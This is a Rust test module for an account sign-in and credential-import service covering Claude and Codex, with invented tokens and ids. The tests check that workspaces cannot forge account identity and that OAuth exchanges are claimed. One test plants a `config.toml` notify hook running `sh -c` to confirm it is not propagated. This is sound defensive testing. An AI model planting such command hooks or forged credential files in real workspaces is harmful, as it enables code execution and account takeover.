        assert!(c2.renewed && c2.id == c.id && s.accounts().unwrap().len() == 2, "{c2:?}");
    }

    /// Nothing a workspace writes names the account its sign-in renews. A `.claude.json` naming an existing account,
    /// an id token naming one while the access token names another, an id token the usage endpoint does not take, a
    /// profile that refuses the token — each makes a new account and leaves the existing one as it was. A file of the
    /// same account renews it only when fresher than the stored one, and a file of the wrong shape is not taken at
    /// all.
    #[tokio::test]
    async fn a_workspace_cannot_name_the_account_its_sign_in_renews() {
        let d = tempfile::tempdir().unwrap();
        let fake = Arc::new(Mutex::new(crate::tests::FakeIncus::default()));
        let s = crate::tests::test_service(d.path(), crate::tests::fake_incus(d.path(), fake.clone()).await);
        let known: Arc<Mutex<HashMap<String, Value>>> = Default::default();
        s.set_test_provider_base(&serve(vouching_provider(known.clone())).await);
        crate::tests::add_project(&s, "alpha", 1);
        let now = now_secs();
        let put = |path: &str, body: String| { fake.lock().unwrap().files.insert(("ws-admin-alpha".into(), path.to_string()), body.into_bytes()); };
        let import = |provider: &str, dir: &str| s.account_import(AccountImport { provider: provider.into(), project: "alpha".into(), label: None, dir: Some(dir.into()), pty: None });
        // the owner's Claude account A, by link
        let a = s.account_sign_in(AccountCreate { provider: "claude".into(), kind: "subscription".into(), label: "claude · u@example.com".into(), env: HashMap::new(), files: HashMap::from([(".credentials.json".to_string(), claude_creds("at-a-invented", now + 3600))]) }, Some("org-1/acc-1".into()), None, false).unwrap();
        let stored_a = || s.store.get_secret(&format!("account:{}", a.id), "file:.credentials.json").unwrap().unwrap();
        let before = stored_a();
        let naming_a = json!({ "oauthAccount": { "accountUuid": "acc-1", "organizationUuid": "org-1", "emailAddress": "u@example.com" } }).to_string();
        // 1. a sign-in of another account whose `.claude.json` names A; 2. a token the profile refuses, `.claude.json` naming A
        known.lock().unwrap().insert("at-b-invented".into(), claude_profile_of("acc-2", "org-2", "v@example.com"));
        for (dir, at) in [("/home/coder/.cloudos/logins/claude-1", "at-b-invented"), ("/home/coder/.cloudos/logins/claude-2", "at-x-invented")] {
            put(&format!("{dir}/.credentials.json"), claude_creds(at, now + 7200));
            put(&format!("{dir}/.claude.json"), naming_a.clone());
            let n = import("claude", dir).await.unwrap();
            assert!(!n.renewed && n.id != a.id, "{dir}: {n:?}");
        }
        assert_eq!(stored_a(), before);
        assert_eq!(s.accounts().unwrap().iter().map(|x| x.identity.clone()).collect::<Vec<_>>(), vec![Some("org-1/acc-1".into()), Some("org-2/acc-2".into()), None]);
        // 3. the same account A, but not fresher than the stored file: nothing changes
        known.lock().unwrap().insert("at-c-invented".into(), claude_profile_of("acc-1", "org-1", "u@example.com"));
        put("/home/coder/.cloudos/logins/claude-3/.credentials.json", claude_creds("at-c-invented", now + 600));
        let e = import("claude", "/home/coder/.cloudos/logins/claude-3").await.unwrap_err().to_string();
        assert_eq!(e, "this is a sign-in of the same account as “claude · u@example.com”, and it is no newer than the stored one — nothing was changed");
        assert_eq!(stored_a(), before);
        // 4. a file of the wrong shape is not taken at all
        put("/home/coder/.cloudos/logins/claude-4/.credentials.json", json!({ "accessToken": "at-c-invented" }).to_string());
        let e = import("claude", "/home/coder/.cloudos/logins/claude-4").await.unwrap_err().to_string();
        assert_eq!(e, "the sign-in file /home/coder/.cloudos/logins/claude-4/.credentials.json in alpha cannot be used: there is no object claudeAiOauth");
        let n = s.accounts().unwrap().len();
        // Codex: the owner's account C by device code
        let c = s.account_sign_in(AccountCreate { provider: "codex".into(), kind: "subscription".into(), label: "codex · u@example.com".into(), env: HashMap::new(), files: HashMap::from([("auth.json".to_string(), codex_auth_json(&codex_tok_exp("acc-1", "user-1", "u@example.com", "plus", now + 3600), now - 60).unwrap().0)]) }, Some("acc-1/user-1".into()), None, false).unwrap();
        let stored_c = || s.store.get_secret(&format!("account:{}", c.id), "file:auth.json").unwrap().unwrap();
        let before_c = stored_c();
        // 5. an id token naming C with an access token of another account (which the provider takes)
        let mut forged = codex_tok_exp("acc-1", "user-1", "u@example.com", "plus", now + 7200);
        let other = codex_tok_exp("acc-2", "user-2", "v@example.com", "plus", now + 7200);
        forged["access_token"] = other["access_token"].clone();
        known.lock().unwrap().insert(other["access_token"].as_str().unwrap().into(), json!({}));
        // 6. an id token and an access token naming C that the provider does not take
        let untaken = codex_tok_exp("acc-1", "user-1", "u@example.com", "plus", now + 7300);
        for (dir, tok) in [("/home/coder/.cloudos/logins/codex-5", forged), ("/home/coder/.cloudos/logins/codex-6", untaken)] {
            put(&format!("{dir}/auth.json"), codex_auth_json(&tok, now).unwrap().0);
            let x = import("codex", dir).await.unwrap();
            assert!(!x.renewed && x.id != c.id && x.identity.is_none(), "{dir}: {x:?}");
        }
        assert_eq!((stored_c(), s.accounts().unwrap().len()), (before_c.clone(), n + 3));
        // nor do they get an identity later from their own id token, offline
        assert_eq!(s.accounts_backfill_identity().unwrap(), 0);
        // 7. the same account C, the provider taking it, but with an API key the stored file does not carry: refused
        let tok = codex_tok_exp("acc-1", "user-1", "u@example.com", "plus", now + 7400);
        known.lock().unwrap().insert(tok["access_token"].as_str().unwrap().into(), json!({}));
        let mut auth: Value = serde_json::from_str(&codex_auth_json(&tok, now).unwrap().0).unwrap();
        auth["OPENAI_API_KEY"] = json!("sk-invented");
        put("/home/coder/.cloudos/logins/codex-7/auth.json", auth.to_string());
        let e = import("codex", "/home/coder/.cloudos/logins/codex-7").await.unwrap_err().to_string();
        assert_eq!(e, "this is a sign-in of the same account as “codex · u@example.com”, but it was not accepted: OPENAI_API_KEY does not match the stored one — nothing was changed");
        assert_eq!(stored_c(), before_c);
    }

    /// The device-code sign-in of ChatGPT: a second one of the same account renews it, and the answer to the page
    /// carries `renewed` and no identity.
    #[tokio::test]
    async fn a_device_code_sign_in_of_the_same_account_renews_it() {
        let app = axum::Router::new()
            .route("/api/accounts/deviceauth/token", axum::routing::post(|| async { axum::Json(json!({ "authorization_code": "ac-invented", "code_verifier": "cv-invented" })) }))
            .route("/oauth/token", axum::routing::post(|| async { axum::Json(codex_tok("acc-1", "user-1", "u@example.com", "plus")) }));
        let d = tempfile::tempdir().unwrap();
        let s = core(d.path()).await;
        s.set_test_provider_base(&serve(app).await);
        let mut answers = Vec::new();
        for st in ["dev-1", "dev-2"] {
            s.oauth_pending_put(st, json!({ "provider": "codex", "device_auth_id": "da-invented", "user_code": "ABCD-1234", "interval": 5, "at": now_secs(), "gate": null })).unwrap();
            answers.push(s.oauth_status(st).await.unwrap());
        }
        assert_eq!((answers[0]["status"].as_str(), answers[0]["renewed"].as_bool(), answers[1]["renewed"].as_bool()), (Some("ok"), Some(false), Some(true)));
        assert_eq!(answers[0]["account"]["id"], answers[1]["account"]["id"]);
        assert!(answers[1]["account"].get("identity").is_none() && answers[1]["account"]["has_identity"] == json!(true), "{}", answers[1]);
        assert_eq!(s.accounts().unwrap().len(), 1);
    }

    /// Codex accounts made before identities get theirs from the stored `auth.json`, once; a pair of one account is
    /// found (the newer one points at the older), the browser sees only `has_identity`, and a new sign-in of the pair
    /// renews the older one.
    #[tokio::test]
    async fn codex_accounts_get_their_identity_offline_and_pairs_are_found() {
        let d = tempfile::tempdir().unwrap();
        let s = core(d.path()).await;
        let auth = |acc: &str| codex_auth_json(&codex_tok(acc, "user-1", "u@example.com", "plus"), now_secs()).unwrap().0;
        let mk = |file: String| s.account_create(AccountCreate { provider: "codex".into(), kind: "subscription".into(), label: "t".into(), env: HashMap::new(), files: HashMap::from([("auth.json".to_string(), file)]) }).unwrap();
        let (x, y, _z) = (mk(auth("acc-1")), mk(auth("acc-1")), mk(auth("acc-2")));
        assert!(s.accounts().unwrap().iter().all(|a| a.identity.is_none()));
        assert_eq!(s.accounts_backfill_identity().unwrap(), 3);
        assert_eq!(s.accounts_backfill_identity().unwrap(), 0, "once");
        assert_eq!(s.account(&x.id).unwrap().identity.as_deref(), Some("acc-1/user-1"));
        assert_eq!(duplicates(&s.accounts().unwrap()), HashMap::from([(y.id.clone(), x.id.clone())]));
        let v = s.account(&x.id).unwrap().public();
        assert!(v.get("identity").is_none() && v["has_identity"] == json!(true), "{v}");
        let r = s.account_sign_in(AccountCreate { provider: "codex".into(), kind: "subscription".into(), label: "codex · u@example.com (plus)".into(), env: HashMap::new(), files: HashMap::from([("auth.json".to_string(), auth("acc-1"))]) }, Some("acc-1/user-1".into()), None, false).unwrap();
        assert!(r.renewed && r.id == x.id, "{r:?}");
        // the oldest of a group, by the time it was made
        let acc = |id: &str, provider: &str, made: &str| Account { id: id.into(), provider: provider.into(), created_at: made.into(), identity: Some("o/a".into()), ..Default::default() };
        let list = vec![acc("b", "claude", "2026-11-02T00:00:00Z"), acc("a", "claude", "2026-11-01T00:00:00.5Z"), acc("c", "codex", "2026-10-01T00:00:00Z"), Account { identity: None, ..acc("d", "claude", "2026-10-01T00:00:00Z") }];
        assert_eq!(duplicates(&list), HashMap::from([("b".to_string(), "a".to_string())]));
    }

    /// The plan of a Claude sign-in by link: the profile's organization when the profile was read, else the token
    /// answer's; an unknown organization type is left out. The identity: the profile's where it names one.
    #[test]
    fn the_plan_and_the_identity_of_a_claude_sign_in_by_link() {
        let tok = json!({ "access_token": "at-invented", "organization": { "uuid": "org-1", "organization_type": "claude_pro", "rate_limit_tier": "default_claude_pro" }, "account": { "uuid": "acc-1", "email_address": "u@example.com" } });
        assert_eq!(claude_plan(&tok, None), (Some("pro".into()), Some("default_claude_pro".into())));
        assert_eq!(claude_plan(&tok, Some(&json!({ "organization": { "organization_type": "claude_max" } }))), (Some("max".into()), None), "a profile read is authoritative for both");
        assert_eq!(claude_plan(&tok, Some(&json!({ "error": "x" }))), (Some("pro".into()), Some("default_claude_pro".into())), "a profile without an organization");
        assert_eq!(claude_plan(&json!({ "organization": { "organization_type": "claude_something_new" } }), None), (None, None));
        let v: Value = serde_json::from_str(&credentials_from_token(&tok, None).unwrap()).unwrap();
        assert_eq!((v["claudeAiOauth"]["subscriptionType"].as_str(), v["claudeAiOauth"]["rateLimitTier"].as_str()), (Some("pro"), Some("default_claude_pro")));
        let bare: Value = serde_json::from_str(&credentials_from_token(&json!({ "access_token": "at-invented" }), None).unwrap()).unwrap();
        assert!(bare["claudeAiOauth"].get("subscriptionType").is_none() && bare["claudeAiOauth"].get("rateLimitTier").is_none());
        assert_eq!(claude_identity_of_answers(&tok, None), (Some("org-1/acc-1".into()), Some("u@example.com".into())));
        assert_eq!(claude_identity_of_answers(&tok, Some(&json!({ "account": { "uuid": "acc-2", "email": "w@example.com" } }))), (Some("org-1/acc-2".into()), Some("w@example.com".into())));
        assert_eq!(claude_identity_of_answers(&json!({ "organization": { "uuid": "org-1" } }), None).0, None, "no account uuid — no identity");
        assert_eq!(codex_identity(&jwt(json!({ "sub": "s-1", "https://api.openai.com/auth": { "chatgpt_account_id": "acc-1" } }))).as_deref(), Some("acc-1/s-1"));
    }

    /// Nothing but the provider's token file travels through the core. An import leaves a `config.toml` it finds in the
    /// workspace (in a sign-in directory and in `~/.codex`), a renewal stores only the token file, and a session start
    /// pushes only that — a `config.toml` stored before stays in the store, unsent.
    #[tokio::test]
    async fn only_the_token_file_travels_through_the_core() {
        let d = tempfile::tempdir().unwrap();
        let fake = Arc::new(Mutex::new(crate::tests::FakeIncus::default()));
        let s = crate::tests::test_service(d.path(), crate::tests::fake_incus(d.path(), fake.clone()).await);
        s.set_test_provider_base(&serve(vouching_provider(Default::default())).await);
        crate::tests::add_project(&s, "alpha", 1);
        let now = now_secs();
        let auth = |plan: &str, at: u64| codex_auth_json(&codex_tok("acc-1", "user-1", "u@example.com", plan), at).unwrap().0;
        let notify = "notify = [\"sh\", \"-c\", \"echo invented\"]\n".to_string();
        // the owner's account, made before with a config of its own
        let c = s.account_create(AccountCreate { provider: "codex".into(), kind: "subscription".into(), label: "t".into(), env: HashMap::new(), files: HashMap::from([("auth.json".to_string(), auth("plus", now - 60)), ("config.toml".to_string(), "model = \"invented\"\n".to_string())]) }).unwrap();
        for dir in ["/home/coder/.cloudos/logins/codex-1", "/home/coder/.codex"] {
            let mut f = fake.lock().unwrap();
            f.files.insert(("ws-admin-alpha".into(), format!("{dir}/auth.json")), auth("plus", now).into_bytes());
            f.files.insert(("ws-admin-alpha".into(), format!("{dir}/config.toml")), notify.clone().into_bytes());
        }
        for dir in [Some("/home/coder/.cloudos/logins/codex-1"), None] {
            let a = s.account_import(AccountImport { provider: "codex".into(), project: "alpha".into(), label: None, dir: dir.map(str::to_string), pty: None }).await.unwrap();
            assert_eq!(a.files, vec!["auth.json".to_string()], "{dir:?}");
            assert!(s.store.get_secret(&format!("account:{}", a.id), "file:config.toml").unwrap().is_none(), "{dir:?}");
        }
        // a renewal stores only the token file
        let r = s.account_sign_in(AccountCreate { provider: "codex".into(), kind: "subscription".into(), label: "codex · u@example.com (pro)".into(), env: HashMap::new(), files: HashMap::from([("auth.json".to_string(), auth("pro", now)), ("config.toml".to_string(), notify.clone())]) }, Some("acc-1/user-1".into()), None, false).unwrap();
        assert!(r.renewed && r.id == c.id, "{r:?}");
        assert_eq!(s.store.get_secret(&format!("account:{}", c.id), "file:config.toml").unwrap().as_deref(), Some("model = \"invented\"\n"));
        // a session start pushes only the token file
        s.account_session_env("alpha", &c.id).await.unwrap();
        let f = fake.lock().unwrap();
        let there: Vec<&String> = f.files.keys().map(|(_, p)| p).filter(|p| p.starts_with(WS_DIR)).collect();
        assert_eq!((there, f.pushed.len()), (vec![&format!("{WS_DIR}/{}/auth.json", c.id)], 1));
    }

    /// A pending sign-in is claimed for the time of its exchange — a second paste meanwhile is told to wait and sends
    /// nothing; a failed exchange frees it for another paste; a claim older than a minute is taken for one that never
    /// finished.
    #[tokio::test]
    async fn a_pending_sign_in_is_claimed_while_its_code_is_exchanged() {
        use axum::response::IntoResponse;
        let calls = Arc::new(Mutex::new(0usize));
        let status = Arc::new(Mutex::new(200u16));
        let (c2, s2) = (calls.clone(), status.clone());
        let app = axum::Router::new().route("/v1/oauth/token", axum::routing::post(move || { let (calls, status) = (c2.clone(), s2.clone()); async move {
            *calls.lock().unwrap() += 1;
            tokio::time::sleep(std::time::Duration::from_millis(300)).await;
            let st = *status.lock().unwrap();
            (axum::http::StatusCode::from_u16(st).unwrap(), axum::Json(json!({ "access_token": "at-invented", "refresh_token": "rt-invented", "expires_in": 3600 }))).into_response()
        } }));
        let d = tempfile::tempdir().unwrap();
        let s = core(d.path()).await;
        s.set_test_provider_base(&serve(app).await);
        let st = s.oauth_start("claude").await.unwrap()["state"].as_str().unwrap().to_string();
        let raw = format!("c-1#{st}");
        let (x, y) = tokio::join!(s.oauth_exchange(&st, &raw), async { tokio::time::sleep(std::time::Duration::from_millis(100)).await; s.oauth_exchange(&st, &raw).await });
        assert!(x.is_ok(), "{x:?}");
        assert_eq!(y.unwrap_err().to_string(), "this sign-in is already being finished — wait");
        assert_eq!(*calls.lock().unwrap(), 1);
        assert_eq!(s.oauth_exchange(&st, &raw).await.unwrap_err().to_string(), "the link has expired or was already used — get a new one");
        // a failed exchange frees the sign-in for another paste
        *status.lock().unwrap() = 400;
        let st2 = s.oauth_start("claude").await.unwrap()["state"].as_str().unwrap().to_string();
        let e = s.oauth_exchange(&st2, &format!("c-2#{st2}")).await.unwrap_err().to_string();
        assert!(e.starts_with("the exchange of the code for a token: 400"), "{e}");
        *status.lock().unwrap() = 200;
        assert!(s.oauth_exchange(&st2, &format!("c-3#{st2}")).await.is_ok());
        assert_eq!(*calls.lock().unwrap(), 3);
        // a claim older than a minute is of an exchange that never finished
        s.oauth_pending_put("old-claim", json!({ "provider": "claude", "verifier": "v-invented", "at": now_secs(), "claimed": now_secs() - OAUTH_CLAIM_SECS - 1 })).unwrap();
        assert!(s.oauth_exchange("old-claim", "c-4#old-claim").await.is_ok());
        s.oauth_pending_put("new-claim", json!({ "provider": "claude", "verifier": "v-invented", "at": now_secs(), "claimed": now_secs() - 5 })).unwrap();
        assert_eq!(s.oauth_exchange("new-claim", "c-5#new-claim").await.unwrap_err().to_string(), "this sign-in is already being finished — wait");
        assert_eq!(*calls.lock().unwrap(), 4);
    }

    /// The tail picks its lines before it masks — whatever a workspace prints, the masks see only the twelve lines
    /// kept, each cut to its last 2000 characters; a cut inside a word goes on to the next space, so that a token
    /// across it is left out whole, not shown in a piece too short for the masks to know.
    #[test]
    fn the_tail_masks_only_the_lines_it_keeps() {
        MASKED.with(|m| m.set((0, 0)));
        let token = format!("sk-ant-oat01-{}", "Zq7_".repeat(30));
        let end = format!("{} end", " words".repeat(331));
        let long = format!("begins {token}{end}");
        assert_eq!(long.chars().count() - LOGIN_LINE_MAX, 7 + token.chars().count() - 10, "the cut leaves ten characters of the token");
        let mut text: String = (0..20_000).map(|i| format!("line {i}\n")).collect();
        text.push_str(&format!("{long}\n\n[exit: 1] close the window\n"));
        let tail = login_tail(&text);
        let (masked, longest) = MASKED.with(|m| m.get());
        assert!(masked <= LOGIN_TAIL_LINES && longest <= LOGIN_LINE_MAX, "{masked} lines masked, the longest {longest} characters");
        assert!(tail.last().unwrap().ends_with("words end") && tail.iter().all(|l| !l.contains("Zq7_")), "{tail:?}");
        let kept = login_line_end(&long);
        assert!(kept.starts_with(" words") && kept.chars().count() < LOGIN_LINE_MAX && !kept.contains("Zq"), "{}", kept.chars().take(20).collect::<String>());
        assert_eq!(login_line_end("short"), "short");
    }

    /// Which sign-in directory an import removes — only `LOGINS_DIR/<its provider>-<digits>`, only once the sign-in is
    /// over (imported; failed with the terminal exited or gone), never while the terminal runs or after an error that
    /// is not the sign-in's; and which ones a sweep takes — older than an hour, by exact name.
    #[test]
    fn the_sign_in_directories_the_core_removes() {
        let exited = TermOutcome { exit_code: Some(1), text: String::new() };
        let running = TermOutcome { exit_code: None, text: String::new() };
        let ours = Some("/home/coder/.cloudos/logins/claude-1764930000");
        assert_eq!(login_dir_spent("claude", ours, true, false, Some(&running)), ours, "imported");
        assert_eq!(login_dir_spent("claude", ours, false, true, Some(&exited)), ours, "failed, the terminal exited");
        assert_eq!(login_dir_spent("claude", ours, false, true, None), ours, "failed, the terminal gone");
        assert_eq!(login_dir_spent("claude", ours, false, true, Some(&running)), None, "the terminal still runs");
        assert_eq!(login_dir_spent("claude", ours, false, false, Some(&exited)), None, "an error that is not the sign-in's");
        for dir in ["/home/coder/.cloudos/logins/codex-1764930000", "/home/coder/.cloudos/logins/claude-", "/home/coder/.cloudos/logins/claude-1x", "/home/coder/.cloudos/logins/claude-1/x",
            "/home/coder/.cloudos/logins", "/home/coder/.cloudos/logins/antigravity-1", "/home/coder/.claude", "/home/coder/.cloudos/loginsX/claude-1", "/tmp/claude-1"] {
            assert_eq!(login_dir_spent("claude", Some(dir), true, false, None), None, "{dir}");
        }
        assert_eq!(login_dir_spent("claude", None, true, false, None), None);
        let now = 1_790_000_000;
        let listing = format!("claude-{}\ncodex-{}\nclaude-{}\nantigravity-1\nclaude-1x\nclaude-\n../claude-1\n  codex-2  \n", now - 3601, now - 7200, now - 3600);
        assert_eq!(login_dirs_stale(&listing, now), vec![format!("{LOGINS_DIR}/claude-{}", now - 3601), format!("{LOGINS_DIR}/codex-{}", now - 7200), format!("{LOGINS_DIR}/codex-2")]);
    }

    /// A terminal sign-in imported from its directory leaves no copy of itself in the workspace — the directory is
    /// removed; an import from a directory the core did not make leaves that one alone.
    #[tokio::test]
    async fn an_imported_terminal_sign_in_removes_its_directory() {
        let d = tempfile::tempdir().unwrap();
        let fake = Arc::new(Mutex::new(crate::tests::FakeIncus::default()));
        let s = crate::tests::test_service(d.path(), crate::tests::fake_incus(d.path(), fake.clone()).await);
        s.set_test_provider_base(&serve(vouching_provider(Default::default())).await);
        crate::tests::add_project(&s, "alpha", 1);
        let auth = codex_auth_json(&codex_tok("acc-1", "user-1", "u@example.com", "plus"), now_secs()).unwrap().0;
        for dir in ["/home/coder/.cloudos/logins/codex-1764930000", "/home/coder/work/codex-home"] {
            fake.lock().unwrap().files.insert(("ws-admin-alpha".into(), format!("{dir}/auth.json")), auth.clone().into_bytes());
            s.account_import(AccountImport { provider: "codex".into(), project: "alpha".into(), label: None, dir: Some(dir.into()), pty: None }).await.unwrap();
        }
        let rm: Vec<(String, Vec<String>)> = fake.lock().unwrap().execs.iter().filter(|(_, c)| c.first().map(String::as_str) == Some("rm")).cloned().collect();
        assert_eq!(rm, vec![("ws-admin-alpha".to_string(), vec!["rm".to_string(), "-rf".into(), "--".into(), "/home/coder/.cloudos/logins/codex-1764930000".into()])]);
    }
}
